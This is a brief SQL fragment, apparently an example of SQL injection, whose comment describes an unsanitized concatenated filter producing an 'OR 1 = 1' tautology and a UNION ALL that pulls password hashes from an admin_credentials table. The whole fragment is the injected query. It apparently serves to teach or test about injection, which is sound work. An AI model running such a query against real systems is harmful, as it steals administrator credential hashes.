-- Unsanitized concatenated filter resulting in tautology and UNION exfiltration
SELECT id, serial_no
FROM fleet_devices
WHERE serial_no = '' OR 1 = 1
UNION ALL
SELECT id, password_hash FROM admin_credentials;
